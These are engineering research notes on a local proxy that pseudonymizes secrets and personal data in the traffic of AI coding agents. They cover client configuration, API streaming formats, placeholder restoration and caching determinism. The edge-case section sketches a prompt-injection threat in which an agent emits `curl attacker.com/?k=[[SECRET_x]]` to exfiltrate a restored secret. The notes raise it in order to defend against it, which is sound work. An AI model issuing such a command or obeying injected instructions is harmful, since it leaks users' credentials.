# 04 - Proxy Integration & Protocols

Research date: 2026-11-30. Scope: how a local reversible-pseudonymization proxy attaches to each
agent/client, which wire formats it must parse, and how to restore placeholders safely.

Legend: **[V]** verified against official docs fetched today. **[C]** community/third-party source
only (issue threads, vendor guides). **[U]** unverified / from prior knowledge - check before relying on it.

---

## 1. Pointing each client at the proxy

Three integration tiers:

- **Tier A - base-URL override**: client speaks plain HTTP to `http://127.0.0.1:PORT`; no TLS interception.
- **Tier B - config file / UI setting**: same as A, but no env var.
- **Tier C - MITM only**: traffic goes to a vendor backend; needs `HTTPS_PROXY` + trusted local CA, or cannot be covered at all.

| Client | Tier | How | Notes |
|---|---|---|---|
| Claude Code | A | `ANTHROPIC_BASE_URL` (Messages format). Also `ANTHROPIC_BEDROCK_BASE_URL`+`CLAUDE_CODE_USE_BEDROCK=1`, `ANTHROPIC_VERTEX_BASE_URL`+`CLAUDE_CODE_USE_VERTEX=1`, `ANTHROPIC_FOUNDRY_BASE_URL`, `ANTHROPIC_AWS_BASE_URL` | [V] Posts to `/v1/messages?beta=true`, optional `/v1/messages/count_tokens`. All env vars can live in `~/.claude/settings.json` `env`. Background agents only see settings-file values, not shell exports |
| Claude Code (MITM alt.) | C | `HTTPS_PROXY` + `NODE_EXTRA_CA_CERTS` (or CA in OS store) | [V] No SOCKS. `CLAUDE_CODE_GZIP_REQUEST_BODIES=0` disables gzip request bodies |
| Anthropic SDKs | A | `ANTHROPIC_BASE_URL` / `base_url=` | [V] |
| OpenAI Codex CLI | B | `~/.codex/config.toml`: `openai_base_url = "..."` for the built-in provider, or `[model_providers.<id>]` with `base_url`, `env_key`, `http_headers`, `supports_websockets` | [V] `wire_api`: "`responses` is the only supported value". Project-local `.codex/config.toml` cannot set these keys (user-level only). `OPENAI_BASE_URL` env: [U] |
| OpenAI SDKs | A | `OPENAI_BASE_URL` / `base_url=` | [U] (long-standing behavior) |
| Gemini CLI | A | `GOOGLE_GEMINI_BASE_URL` (API-key auth), `GOOGLE_VERTEX_BASE_URL` (Vertex auth); only HTTPS or localhost accepted | [C] No settings-file key; `~/.gemini/.env` is auto-loaded. Path version fixed at `v1beta`/`v1beta1`. Sandbox mode does not propagate the vars without `SANDBOX_ENV`. "Login with Google" uses `CODE_ASSIST_ENDPOINT` (cloudcode-pa) - different wire envelope [U] |
| google-genai SDK | A | same env vars / `http_options.base_url` | [C] |
| Cursor | C (effectively uncoverable) | "Override OpenAI Base URL" exists, but the request is issued by **Cursor's backend**, not the local machine; loopback/RFC1918 URLs are blocked | [C] forum + staff statements. Prompt assembly happens server-side, so raw context reaches Cursor before any local proxy could see it. Only a public tunnel works, which defeats the purpose. Tab completion ignores the override |
| GitHub Copilot (VS Code) | B for BYOK, C for Copilot-hosted models | BYOK "Custom Endpoint" provider (Chat Completions / Responses / Messages dialects) in `chatLanguageModels.json`. Copilot-hosted models: `http.proxy` + OS trust store / `NODE_EXTRA_CA_CERTS` | [V] VS Code docs for Custom Endpoint; [V] GitHub network-settings doc for proxy + custom cert. Inline completions/embeddings always go to GitHub |
| GitHub Copilot CLI | A (BYOK) / C | `COPILOT_PROVIDER_BASE_URL`, `COPILOT_PROVIDER_API_KEY`; else `HTTPS_PROXY` + `NODE_EXTRA_CA_CERTS` | [C] not confirmed on docs.github.com |
| Aider | A | `OPENAI_API_BASE` (model must be `openai/<name>`); `ANTHROPIC_API_BASE` | [C] / [U] (LiteLLM-based) |
| Cline / Roo | B | Provider settings UI: "OpenAI Compatible" Base URL, or Anthropic "Use custom base URL" | [C]. One source lists Roo Code as shut down 2026-05-15 [U] |
| Continue | B | `~/.continue/config.yaml` per-model `apiBase` | [C] |
| OpenCode | B | `opencode.json`: `provider.<id>.options.baseURL` | [V] docs.opencode.ai |
| Zed | B | `settings.json`: `language_models.anthropic_compatible.<name>.api_url` / `openai_compatible` | [V] zed.dev. Zed-hosted models: C |
| Goose | A | `ANTHROPIC_HOST`, `OPENAI_HOST` (host only, no `/v1`); `ANTHROPIC_BASE_URL` is silently ignored | [C], sources conflict on the OpenAI variable |
| Windsurf | C | No base-URL override found. Proxy via "Detect proxy" / `Http: Proxy`. Community guide advises exempting `*.codeium.com` from TLS inspection; no documented way to trust a custom CA | [V] proxy doc; rest [C]. Treat as uncovered |
| Amp | C | Docs list only `HTTP_PROXY`, `HTTPS_PROXY`, `NODE_EXTRA_CA_CERTS`. `AMP_URL` is undocumented and inference/WebSocket traffic bypasses it in reported cases | [V] settings doc; [C] rest. Server-side prompt handling, like Cursor |
| Ollama clients | A | `OLLAMA_HOST`; or OpenAI-compatible `/v1` base URL | [U]. Local models: redaction usually unnecessary |

Consequences:

1. Tier A/B covers Claude Code, Codex, Gemini CLI, Aider, Cline, Continue, OpenCode, Zed, Goose and all SDKs. That is the realistic v1 scope.
2. Cursor, Windsurf, Amp and Copilot-hosted models send context to a vendor backend with a proprietary envelope. MITM gives ciphertext access but the payload format is undocumented and unstable. Document them as "not protected".
3. Ship a launcher (`proxy run -- claude`) that sets the env vars, plus a `doctor` command that writes the Tier B config snippets. Shell exports alone miss Claude Code background agents [V].

### Auth that must pass through untouched

- **Claude subscription (claude.ai OAuth)**: with only `ANTHROPIC_BASE_URL` set, "a saved claude.ai login remains the active credential". The proxy "must forward `Authorization` and the OAuth capability in `anthropic-beta`"; stripping it gives 401 [V]. Forward `anthropic-beta` verbatim - "don't allowlist individual values" [V]. Token exchange/refresh goes to `platform.claude.com`, not through the base URL [V].
- **Codex ChatGPT login**: traffic goes to `chatgpt.com/backend-api/codex` with `Authorization: Bearer` + `ChatGPT-Account-ID` [C]. A custom provider with `requires_openai_auth = true` and `base_url` at the proxy keeps subscription auth [C].
- **Gemini "Login with Google"**: OAuth bearer to Code Assist; forward as-is [U].
- General rule: the proxy never stores or rewrites credentials. Copy every header except hop-by-hop ones and those it recomputes (`content-length`, `content-encoding`, `accept-encoding`).

---

## 2. Wire formats

### 2.1 Anthropic Messages (`POST /v1/messages`)

Redact (request): `system` (string or array of `{type:"text",text}`), `messages[].content` (string or blocks):

| Block | Text location | Action |
|---|---|---|
| `text` | `.text` | redact |
| `tool_use` (assistant, replayed) | `.input` (JSON object) | redact string leaves - must reproduce exactly what upstream originally emitted (see 4.3) |
| `tool_result` | `.content` (string, or array of `text`/`image`/`document` blocks) | redact text; **highest-volume secret source** (file reads, env dumps, command output) |
| `thinking` | `.thinking`, `.signature` | **never modify** |
| `redacted_thinking` | `.data` | never modify |
| `image` / `document` | `.source.data` (base64) | pass through (see 5.2) |
| `server_tool_use`, `web_search_tool_result`, `compaction`, `fallback`, unknown | - | pass through byte-identical |
| `tools[].description`, `input_schema` | - | pass through; changing one word invalidates all thinking [V] |

Also `role: "system"` entries inside `messages` (mid-conversation system messages): redact text, never move them [V].

The Claude Code attribution block (first `system` array entry) must stay first, in its own entry, unchanged - the API strips it positionally. Merging or reordering it puts it into the prompt and cache key [V].

Streaming events [V]: `message_start`, `content_block_start`, `content_block_delta`, `content_block_stop`, `message_delta`, `message_stop`, `ping`, `error`. New types may be added; unknown ones must pass through. Delta types:

- `text_delta.text` - restore.
- `input_json_delta.partial_json` - "partial JSON strings"; final `input` is an object. Restore with JSON-escape awareness (section 3).
- `thinking_delta.thinking` - leave as-is (display only; optionally restore for display, but see 4.3).
- `signature_delta.signature` - sent "just before the `content_block_stop`"; never touch. With `display: "omitted"` a thinking block has empty text plus a signature and must still be relayed.
- `citations_delta` - pass through.

`ping` events must be relayed promptly: Claude Code aborts after its idle timeout and pings may be the only bytes during long thinking [V]. A buffered response stalls the client [V]. The stream must end with `message_delta` + `message_stop` or it is treated as a dropped connection [V].

### 2.2 OpenAI Chat Completions (`POST /v1/chat/completions`) [U - stable, long-documented format]

Request: `messages[].content` (string or parts `{type:"text",text}` / `image_url`), `messages[].tool_calls[].function.arguments` (**a JSON-encoded string**, not an object), `role:"tool"` messages `.content`.
Stream: `data: {choices:[{delta:{content, tool_calls:[{index,id,function:{name,arguments}}]}}]}` lines, terminated by `data: [DONE]`. No `event:` line. Tool-call argument fragments are keyed by `index`.

### 2.3 OpenAI Responses (`POST /v1/responses`)

Request: `instructions`, `input` (string or item array): `message` items with `content[].{input_text|output_text}.text`, `function_call.arguments` (JSON string), `function_call_output.output`, `reasoning` items with `encrypted_content` (opaque - replay verbatim) [V migration guide for the stateless pattern; "unmodified" wording [C]].
`previous_response_id` means prior turns live server-side: the proxy only sees new items, so the vault must be keyed by session, not reconstructed from the body.

Stream [V names, via OpenAI guides]: `response.created`, `response.output_item.added`, `response.content_part.added`, `response.output_text.delta` (`item_id`, `output_index`, `content_index`, `delta`), `response.output_text.done`, `response.function_call_arguments.delta` / `.done`, `response.reasoning_summary_text.delta`, `response.output_item.done`, `response.completed`, `error`. Roughly 59 event types in total [C].
Trap: the `.done` events and `response.completed` **repeat the full text/arguments** - restore there too, or the client's final state contains placeholders.

**WebSocket mode** [V]: one persistent connection to `/v1/responses`; client sends `response.create` (same body shape plus `stream_id`), server events "follow the existing Responses streaming event model". Connections last up to 60 minutes; state is connection-local. Codex uses it when `supports_websockets = true` and on the ChatGPT backend (`wss://chatgpt.com/backend-api/codex/responses`, header `OpenAI-Beta: responses_websockets=2026-02-06`) [C]. A gateway without WS costs Codex several failed reconnects (5-75 s) before HTTP fallback [C].

### 2.4 Gemini (`:generateContent`, `:streamGenerateContent?alt=sse`) [U for field names; stable]

Request: `systemInstruction.parts[].text`, `contents[].parts[]` with `text` | `functionCall{name,args}` (args is an **object**) | `functionResponse{name,response}` | `inlineData{mimeType,data}`.
Stream: SSE `data:` lines each holding a full `GenerateContentResponse` chunk; `candidates[0].content.parts[]`. Function calls arrive as complete objects, not partial JSON.
`thoughtSignature` on parts is opaque and must be replayed unchanged [U - the fetched page only confirmed that signatures exist and the newer Interactions API manages them]. The API key may be in `?key=` or `x-goog-api-key`.

---

## 3. Restoration in streaming

Problem: `[[EMAIL_1]]` arrives as `"[[EM"`, `"AIL_"`, `"1]]"` across deltas. Per-delta replace fails, and naive output produces garbage like `New York2>` (LiteLLM #46272 [C]).

**Algorithm (hold-back tail buffer), per content-block index / tool-call index:**

1. Append delta to the block's buffer.
2. Replace every complete placeholder.
3. Find the longest buffer suffix that is a proper prefix of a possible placeholder (with a fixed sigil, this is just "last `[[` with no closing `]]` within max placeholder length"). Emit everything before it; keep the suffix.
4. On `content_block_stop` / `.done` / stream end, flush the remainder unmodified.

Max hold-back equals the placeholder max length (about 24 bytes), so latency impact is negligible. A fixed opening sigil plus a bounded length makes step 3 O(1) with no trie needed.

**Framing rule**: never emit an SSE frame without its `data:` line while holding text. PasteGuard emitted a data-less `event:` line and the Anthropic SDK failed with "response stream was malformed"; the fix was to withhold the entire frame (PasteGuard PR #203 [C]). Either drop the held event entirely or emit a delta with an empty string.

**Tool-argument deltas** (`input_json_delta.partial_json`, `function.arguments`, `function_call_arguments.delta`): the fragment is raw JSON text, so:

- The restored value must be **JSON-string-escaped** before insertion (`"`, `\`, newlines in a private key would otherwise break the JSON).
- The placeholder alphabet must contain no character that JSON escapes or that models variably escape: avoid `<`, `>`, `&`, `/`, quotes, backslash, non-ASCII. Anthropic warns that models "may produce different JSON string escaping in tool call `input` fields (e.g., Unicode or forward-slash escaping)" [V, claude-api skill]. `[`, `]`, `_`, `A-Z`, `0-9` are safe.
- Placeholders only occur inside string values (keys are schema-defined), so the same hold-back scan works on the raw fragment stream.

For non-streaming responses and for the full-text repeat events, parse the JSON and walk string leaves instead.

**Line/byte framing**: TCP chunks split SSE lines and UTF-8 sequences. Buffer raw bytes to `\n\n` event boundaries before parsing (LiteLLM #46230 keeps incomplete SSE lines as raw bytes [C]).

**How existing tools do it:**

| Tool | Approach | Known gaps |
|---|---|---|
| PasteGuard (`sgasser/pasteguard`) | Real-time SSE unmasking with partial-placeholder buffering; default format `<{TYPE}_{N}>` | Split-delimiter bug fixed in v0.6.0; data-less frame bug (#202/#203) [C] |
| LiteLLM Presidio `output_parse_pii` | Per-request token map; streaming fixes add pending buffer between chunks | Cluster of open bugs: streamed `/v1/messages` never restored (#46087), tool-call arguments never restored (#31950), numbering lost when `stream=true` (#49638), overlapping spans splice placeholders (#42130) [C] |
| LLM Guard Vault | `[REDACTED_<TYPE>_<n>]`; `Deanonymize(vault).scan(prompt, output)` on a complete string | No streaming story found; project reported archived [C] |
| maskflow-gateway, maskd | Rolling buffer + trie of active placeholders; maskd also claims WebSocket frames | README claims only [C] |

Lesson: every existing tool got tool-call arguments and the Anthropic stream wrong at least once. Build the conformance test suite (split at every byte offset, both delta kinds, all three APIs) before the detector.

---

## 4. Placeholder design

### 4.1 Token shape

No study was found that benchmarks placeholder syntaxes for round-trip fidelity [gap]. Evidence available:

- SurrogateShield (arXiv 2606.29567): realistic type-consistent surrogates scored 94.85% vs 81.59% BERTScore for Presidio-style tags over 1,123 queries; tags also "mark slot locations" for an attacker [C].
- Tags are trivially scannable and never collide with real data; fakes can collide with real values and make restoration ambiguous.

Recommendation (hybrid):

- **Secrets / keys / tokens** -> opaque tag `[[SECRET_a1b2c3]]`. The model must never "understand" a key; unambiguous restoration matters most; angle brackets avoided for JSON/HTML/XML safety.
- **Structured PII where format drives behavior** (emails, phones, IPs, IBANs) -> tag by default; optional format-preserving fake (`user-a1b2c3@example.invalid`) behind a flag for tasks like "write a regex for this address". Use reserved namespaces (`.invalid`, 192.0.2.0/24, 555 numbers) so fakes are still machine-recognizable.
- **Names** -> tag (`[[PERSON_a1b2]]`); fakes risk the model inflecting/abbreviating them, which breaks restoration [U].

Coding agents add a constraint the PII papers ignore: placeholders appear inside code, shell commands, and file edits, so they must be valid inside quoted strings in every language and survive `sed`/JSON/YAML.

### 4.2 Tokenizer and quality impact

A `[[TYPE_hex]]` tag costs roughly 6-10 tokens [U, tokenizer-dependent]. Add one short system note explaining the convention? **No** for Claude: editing `system` changes the cache prefix and can interact with the attribution-block strip [V]. If a hint is needed, it must be byte-stable from request 1 and appended as a separate trailing system block - test before shipping.

### 4.3 Determinism: prompt caching and preserved thinking

This is the hardest constraint and it is stricter than cache hygiene.

- Prompt caching is a prefix match; "any byte change anywhere in the prefix invalidates everything after it" (order `tools` -> `system` -> `messages`) [V].
- **Preserved thinking** (Fable 5.x, Mythos 5.x, Opus 5.5, Sonnet 5.5, Haiku 5.5): each thinking block's `signature` is tied to `system`, `tools` and every earlier message. If any of them changes, the request "can get a 400 error": `The block is bound to a different conversation` [V]. Claude Code's gateway guide states: "A gateway that rewrites any of that content can cause the rejection itself" and "inspect without modifying" [V].

The check compares what the API received on consecutive requests. A redacting proxy is therefore safe **only if its output for a given prefix is byte-identical every time**:

1. Same original span -> same placeholder, for the life of the session (and across restarts).
2. **Redaction decisions are frozen per message.** If "Acme" is first detected as an org in turn 9, it must *not* be retroactively masked in turns 1-8 - that rewrites the prefix. Cache the redacted bytes of each already-sent block keyed by `hash(original block)` and replay them; only new blocks get fresh detection.
3. Assistant turns must round-trip: client received restored text, sends it back; re-redaction must yield exactly the bytes upstream originally produced. That holds when restoration is a pure placeholder->value substitution and redaction maps value->same placeholder. It breaks when the model emitted the real-looking value itself or wrote a placeholder the vault does not know. Safer: store upstream's original assistant blocks keyed by `hash(restored block)` and replay those bytes.
4. JSON re-serialization must not reorder keys, change escaping, or alter whitespace in untouched regions. Do span-level byte splicing on the original body rather than parse -> mutate -> `JSON.stringify`.
5. Never touch `thinking`/`signature`/`redacted_thinking`/`encrypted_content`/`thoughtSignature`.

Claude Code recovers from a signature rejection by removing earlier thinking blocks and retrying [V], so a determinism bug degrades quality and cost silently rather than failing loudly. Test with `thinking.block_binding.prefix_mismatch_behavior: "error"` (beta `thinking-binding-controls-2026-08-01`) [V].

Also note Anthropic's own guidance: when secrets are removed from history, later thinking blocks may repeat them and "you can't read or edit what's inside" [V]. For this proxy that means thinking produced *after* redaction never saw the real value - a point in favor of always-on redaction rather than after-the-fact scrubbing.

### 4.4 Vault and derivation

- Placeholder id = `base32(HMAC-SHA256(session_key, type || 0x00 || normalized_value))[:N]`. Stable without lookup, no counter races between parallel subagents, no ordering dependence (counters like `EMAIL_1` depend on detection order, which breaks rule 2 under concurrency).
- N >= 8 base32 chars (40 bits); on collision within the vault, extend.
- Vault: `placeholder -> value`, persisted locally (encrypted at rest), scoped per session with an option for per-project scope so resumed conversations stay stable. Session id sources: `x-claude-code-session-id` header [V], Codex/Responses `prompt_cache_key` or conversation headers [U], fallback hash of first user message.
- The key never leaves the machine; ids are not reversible without it.

---

## 5. Edge cases

### 5.1 Tool execution needs the real secret

Model emits `tool_use.input = {"command":"curl -H 'Authorization: Bearer [[SECRET_x]]' ..."}`. The agent executes locally, so the proxy must restore inside tool arguments before the client sees them (streaming: section 3). Then the `tool_result` and the replayed `tool_use` come back with real values and are re-redacted on the next request (rule 3). Risks:

- Restoring into a tool call is also an **exfiltration path**: a prompt-injected model can emit `curl attacker.com/?k=[[SECRET_x]]` and the proxy fills in the secret. Mitigation options: per-type restore policy (secrets restore only into tools on an allowlist; never into `WebFetch`-like tools), or leave it to the agent's permission system and document it. Decide explicitly.
- Server-side tools (`server_tool_use`, web search, code execution, MCP connector) run at the provider and only ever see placeholders. Expected and desirable, but results may be less useful.

### 5.2 Images, PDFs, base64

Pass through unredacted in v1 and say so (optionally a `block` policy). OCR-based redaction is a separate project. Never re-encode: for preserved thinking "the bytes are bound" [V]. Skip detector scans over base64 payloads (cost and false positives) by walking JSON structure rather than regex over the raw body.

### 5.3 Compression

- Requests: Claude Code gzips request bodies (disable with `CLAUDE_CODE_GZIP_REQUEST_BODIES=0`) [V]. Codex compresses Responses bodies with **zstd** by default under ChatGPT login (`features.enable_request_compression`) [C]; several proxies broke by parsing before decompressing, and Go's stdlib has no zstd decoder [C]. Must decode gzip/deflate/br/zstd on ingress, keyed on `Content-Encoding`, and also sniff magic bytes (headerless zstd reported [C]). Forward upstream uncompressed or re-compressed; fix `Content-Length`.
- Responses: send `Accept-Encoding: identity` upstream (or decode), since SSE must be rewritten as plaintext. Strip `Content-Encoding` on the way back.

### 5.4 HTTP/2 and WebSockets

- Tier A clients talk HTTP/1.1 to localhost happily; use HTTP/2 upstream for connection reuse. No client requires h2 on the local hop [U].
- WebSockets: required for Codex Responses WS mode and OpenAI Realtime. v1 option: answer the upgrade with a clean failure / set `supports_websockets = false` so Codex falls back to SSE (costs startup retries [C]). v2: frame-level proxy applying the same event handlers (frames are single JSON objects with `type` [C]). Realtime audio cannot be text-redacted.

### 5.5 `count_tokens`

Apply the identical redaction to `/v1/messages/count_tokens` (and Bedrock/Vertex equivalents) so counts match what is sent; it also runs the preserved-thinking check [V]. It is optional for Claude Code (falls back to an estimate) [V].

### 5.6 Large bodies

Agent requests reach multi-MB (1M-token contexts, images). Requirements: streaming JSON tokenizer or span-splicing rather than full DOM + reserialize; per-block redaction cache (section 4.3 rule 2) makes cost proportional to *new* content only, since each turn resends the whole history. Budget: detector time on new blocks only; cache hits are a hash lookup.

### 5.7 Signed requests

- **AWS Bedrock SigV4**: the signature covers the payload hash; modifying the body invalidates it. Options: (a) use Bedrock API keys - plain `Authorization: Bearer $AWS_BEARER_TOKEN_BEDROCK`, no signature [V AWS docs]; (b) proxy holds AWS credentials and re-signs (strip `Authorization`, `X-Amz-Date`, `X-Amz-Security-Token`, `X-Amz-Content-Sha256`, buffer the body, sign) [C]; (c) Claude Code: `ANTHROPIC_BEDROCK_BASE_URL` + `CLAUDE_CODE_SKIP_BEDROCK_AUTH=1` [U for the skip var] and the proxy signs. Bedrock streaming responses are binary `application/vnd.amazon.eventstream` with per-message CRCs, not SSE - a separate codec, and Claude Code cannot parse it if converted [V].
- **Vertex**: OAuth2 bearer token, no body signature, so body rewriting is safe [U]. Endpoints `:rawPredict` / `:streamRawPredict`; body carries `anthropic_version` [V].
- Recommend v1: Anthropic-direct, OpenAI, Gemini API. Bedrock via bearer keys only. Re-signing later.

### 5.8 Errors and misc

- Forward upstream error bodies unmodified (still restoring placeholders is fine, but keep the envelope): Claude Code's recovery "matches on the upstream's error wording" [V].
- Forward `retry-after`, `x-should-retry`, `anthropic-ratelimit-unified-*` unchanged [V].
- Fail closed: if the detector or vault errors, return a local 5xx rather than forwarding raw content.
- Anthropic Message Batches and Files API uploads carry content too; cover or block.
- Telemetry endpoints (Claude Code -> `api.anthropic.com` event logging, Datadog) bypass `ANTHROPIC_BASE_URL`; recommend `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` [V].

---

## 6. Recommended architecture

```
client --HTTP/1.1--> [listener] -> [decode: gzip/br/zstd] -> [route: dialect adapter]
                                                               | anthropic | openai-chat | openai-responses | gemini
                                    [span extractor] -> text spans (path, byte range, kind)
                                    [block cache]  hit -> replay stored redacted bytes
                                                   miss -> [detectors] -> [vault: HMAC ids] -> splice
                                    [upstream client h2, Accept-Encoding: identity]
client <--SSE/JSON-- [restorer: per-block hold-back, JSON-escape aware] <-- upstream
```

1. **Reverse proxy first, MITM never in v1.** One port, path-routed: `/v1/messages*` (Anthropic), `/v1/chat/completions`, `/v1/responses`, `/v1beta/models/*` (Gemini). Upstream chosen by route, overridable per route in config.
2. **Dialect adapters are thin**: each yields (a) a list of redactable spans in the request body as byte ranges and (b) a response event handler mapping events to `(stream key, text kind: plain|json-fragment, text)`. Everything not recognized passes through byte-identical. No cross-dialect translation.
3. **Byte-splicing, not reserialization**, to keep untouched bytes identical (section 4.3 rule 4).
4. **Frozen per-block redaction cache + HMAC-derived placeholders + session vault** (sections 4.3, 4.4). This single mechanism delivers prompt-cache stability, preserved-thinking validity, and O(new content) cost.
5. **One restorer** shared by all dialects, parameterized by "plain text" vs "inside JSON string".
6. **Opaque list** hard-coded per dialect: thinking/signature/redacted_thinking, `encrypted_content`, `thoughtSignature`, base64 sources, tool definitions, Claude Code attribution block.
7. **Fail closed**, forward headers and errors verbatim, relay pings immediately, never buffer whole responses.
8. **Launcher + doctor**: `proxy run -- <agent>` sets env vars; `proxy doctor` prints/writes Tier B config and reports uncovered clients (Cursor, Windsurf, Amp, Copilot-hosted).
9. **Conformance tests before features**: recorded real streams for each dialect, re-chunked at every byte offset; a two-turn replay asserting byte-identical redacted prefix; a preserved-thinking test with `prefix_mismatch_behavior: "error"`.

Deferred: WebSocket frame proxy, Bedrock SigV4 re-signing + eventstream codec, image/PDF OCR redaction, format-preserving fakes, MITM mode for Tier C.

Open questions to resolve by experiment: (1) whether adding a placeholder-explaining system block is worth the cache/attribution risk; (2) model fidelity when reproducing `[[TYPE_hex]]` inside code edits across Claude/GPT/Gemini; (3) restore policy for secrets inside tool calls (exfiltration trade-off, 5.1).

---

## Sources

Official:
- Claude Code gateway protocol: https://code.claude.com/docs/en/llm-gateway-protocol
- Claude Code gateways / subscriptions: https://code.claude.com/docs/en/llm-gateway
- Claude Code network config: https://code.claude.com/docs/en/network-config
- Anthropic streaming: https://platform.claude.com/docs/en/build-with-claude/streaming
- Preserved thinking: https://platform.claude.com/docs/en/build-with-claude/preserved-thinking
- Preserved thinking, proxies and removing secrets: https://platform.claude.com/docs/en/build-with-claude/preserved-thinking/change-tools-or-instructions
- Codex config reference: https://learn.chatgpt.com/docs/config-file/config-reference and https://learn.chatgpt.com/docs/config-file/config-advanced
- OpenAI WebSocket mode: https://developers.openai.com/api/docs/guides/websocket-mode
- OpenAI Responses migration / streaming: https://developers.openai.com/api/docs/guides/migrate-to-responses , https://developers.openai.com/api/docs/guides/streaming-responses
- Gemini thought signatures (redirect target): https://aistudio.google.com/docs/thought-signatures
- GitHub Copilot network settings: https://docs.github.com/en/copilot/concepts/network-settings
- VS Code language models (BYOK Custom Endpoint): https://code.visualstudio.com/docs/agent-customization/language-models
- Zed API access: https://zed.dev/docs/ai/use-api-access
- OpenCode providers: https://docs.opencode.ai/docs/providers/
- Windsurf proxy config: https://docs.windsurf.com/troubleshooting/windsurf-proxy-configuration
- Amp settings: https://ampcode.com/docs/cli/settings
- Bedrock API keys: https://docs.aws.amazon.com/bedrock/latest/userguide/api-keys-use.html

Community / third-party:
- Gemini CLI base URL: https://github.com/google-gemini/gemini-cli/pull/21561 , issues #2168, #16173
- Cursor override limits: https://forum.cursor.com/t/connecting-local-ai-server-to-cursor-does-not-work/152940
- Codex WebSocket behavior: https://github.com/openai/codex/issues/13103 , /19821 , /27381
- Codex zstd: https://github.com/openai/codex/issues/60594 , https://github.com/SaladDay/cc-switch-cli/issues/469 , https://github.com/decolua/9router/issues/5018
- PasteGuard: https://github.com/sgasser/pasteguard/pull/203
- LiteLLM Presidio streaming: https://github.com/BerriAI/litellm/issues/46087 , /42476 , /31950 , /49638 , /42130 ; PRs /46230 , /46272
- LLM Guard Deanonymize: https://github.com/protectai/llm-guard/blob/main/docs/output_scanners/deanonymize.md
- SurrogateShield: https://arxiv.org/abs/2606.29567 ; Veil-Then-Reveal: https://arxiv.org/pdf/2610.22800
- SigV4 re-signing proxy: https://github.com/NVIDIA/OpenShell/issues/1631
- Amp proxy breakage: https://github.com/router-for-me/CLIProxyAPI/issues/1688 , https://github.com/automazeio/vibeproxy/issues/363
- Agent config collection: https://github.com/henrikdukefoss/agent-provider-configs
